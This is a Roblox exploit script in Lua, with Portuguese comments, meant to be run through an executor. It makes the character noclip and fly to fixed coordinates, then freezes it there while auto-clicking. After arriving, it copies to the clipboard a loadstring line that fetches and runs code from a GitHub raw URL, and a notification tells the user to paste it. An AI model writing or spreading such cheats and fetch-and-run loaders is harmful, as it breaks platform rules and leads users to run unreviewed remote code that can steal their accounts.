-- Script: Sobe -> Vai até coordenadas -> Copia loadstring + Mensagem Roblox | NoClip + Flutuar + Clicar infinito (Sem GUI)
-- Ativa automaticamente ao executar

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local VirtualInputManager = game:GetService("VirtualInputManager")
local StarterGui = game:GetService("StarterGui")

local player = Players.LocalPlayer
local character = player.Character or player.CharacterAdded:Wait()
local hrp = character:WaitForChild("HumanoidRootPart")
local humanoid = character:WaitForChild("Humanoid")

-- Configurações
local destino = Vector3.new(318, -4, -549)
local velocidade = 60
local alturaSubida = 200
local chegou = false

-- Texto para copiar
local textoParaCopiar = 'loadstring(game:HttpGet("https://raw.githubusercontent.com/lucasdanielbt57-hue/Bab9199/refs/heads/main/README.md"))()'

-- Ativa NoClip e flutuação
local function ativarNoClip()
    for _, parte in pairs(character:GetDescendants()) do
        if parte:IsA("BasePart") then
            parte.CanCollide = false
        end
    end
end

-- Mantém NoClip e flutuação ativos continuamente
RunService.Stepped:Connect(function()
    if character and character:FindFirstChild("HumanoidRootPart") then
        ativarNoClip()
        hrp.Velocity = Vector3.new(0, 0, 0)
        hrp.RotVelocity = Vector3.new(0, 0, 0)
        humanoid.PlatformStand = true
        humanoid.Sit = false
    end
end)

-- Função para mover suavemente até um ponto
local function moverAte(pontoAlvo, callback)
    local conexao
    conexao = RunService.Heartbeat:Connect(function(dt)
        if chegou then
            conexao:Disconnect()
            return
        end
        
        local posicaoAtual = hrp.Position
        local direcao = pontoAlvo - posicaoAtual
        local distancia = direcao.Magnitude
        
        if distancia <= 1 then
            hrp.CFrame = CFrame.new(pontoAlvo)
            conexao:Disconnect()
            if callback then callback() end
            return
        end
        
        local passo = direcao.Unit * velocidade * dt
        if passo.Magnitude > distancia then
            passo = direcao
        end
        
        hrp.CFrame = CFrame.new(posicaoAtual + passo)
    end)
end

-- Função para clicar na frente do player
local function clicarNaFrente()
    local frente = hrp.CFrame.LookVector * 5
    local posicaoFrente = hrp.Position + frente
    
    local camera = workspace.CurrentCamera
    local pontoTela, naTela = camera:WorldToViewportPoint(posicaoFrente)
    
    if naTela then
        VirtualInputManager:SendMouseButtonEvent(pontoTela.X, pontoTela.Y, 0, true, game, 1)
        task.wait(0.05)
        VirtualInputManager:SendMouseButtonEvent(pontoTela.X, pontoTela.Y, 0, false, game, 1)
    end
end

-- Função para ficar clicando infinitamente
local function ficarClicando()
    while true do
        clicarNaFrente()
        task.wait(0.1)
    end
end

-- Função para copiar texto pra área de transferência
local function copiarTexto(texto)
    -- Tenta usar setclipboard (método dos executores)
    if setclipboard then
        setclipboard(texto)
        return true
    end
    
    -- Fallback: tenta outras funções comuns de executores
    if toclipboard then
        toclipboard(texto)
        return true
    end
    
    if clipboard then
        clipboard(texto)
        return true
    end
    
    return false
end

-- Função para mostrar mensagem do Roblox
local function mostrarMensagemRoblox(titulo, texto, duracao)
    duracao = duracao or 5
    pcall(function()
        StarterGui:SetCore("SendNotification", {
            Title = titulo,
            Text = texto,
            Duration = duracao,
            Icon = "rbxassetid://2541869220" -- Ícone de check verde
        })
    end)
end

-- Função para congelar no ar (trava tudo)
local function congelarNoAr()
    local posicaoFinal = hrp.CFrame
    
    while true do
        hrp.CFrame = posicaoFinal
        hrp.Velocity = Vector3.new(0, 0, 0)
        hrp.RotVelocity = Vector3.new(0, 0, 0)
        hrp.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
        hrp.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
        
        for _, parte in pairs(character:GetDescendants()) do
            if parte:IsA("BasePart") then
                parte.Velocity = Vector3.new(0, 0, 0)
                parte.RotVelocity = Vector3.new(0, 0, 0)
                parte.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
                parte.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
            end
        end
        
        task.wait()
    end
end

-- Aguarda personagem carregar
if not player.Character then
    player.CharacterAdded:Wait()
    character = player.Character
    hrp = character:WaitForChild("HumanoidRootPart")
    humanoid = character:WaitForChild("Humanoid")
end

-- Ativa NoClip imediatamente
ativarNoClip()

-- Ponto acima do player (sobe pra cima primeiro)
local pontoAcima = Vector3.new(hrp.Position.X, hrp.Position.Y + alturaSubida, hrp.Position.Z)

print("🚀 Subindo pra cima...")
moverAte(pontoAcima, function()
    print("⬆️ Subiu! Agora indo para X:318 Y:-4 Z:-549...")
    
    moverAte(destino, function()
        chegou = true
        task.wait(0.3)
        
        -- Copia o loadstring
        local copiou = copiarTexto(textoParaCopiar)
        
        -- Mostra mensagem do Roblox
        if copiou then
            mostrarMensagemRoblox(
                "✅ Script Copiado!",
                "O loadstring foi copiado para a área de transferência. Cole com Ctrl+V!",
                8
            )
            print("✅ Loadstring copiado com sucesso!")
        else
            mostrarMensagemRoblox(
                "⚠️ Atenção",
                "Não foi possível copiar automaticamente. Verifique o console (F9).",
                8
            )
            print("⚠️ Não foi possível copiar. Texto: " .. textoParaCopiar)
        end
        
        -- Inicia cliques infinitos e congelamento
        task.spawn(ficarClicando)
        congelarNoAr()
    end)
end)
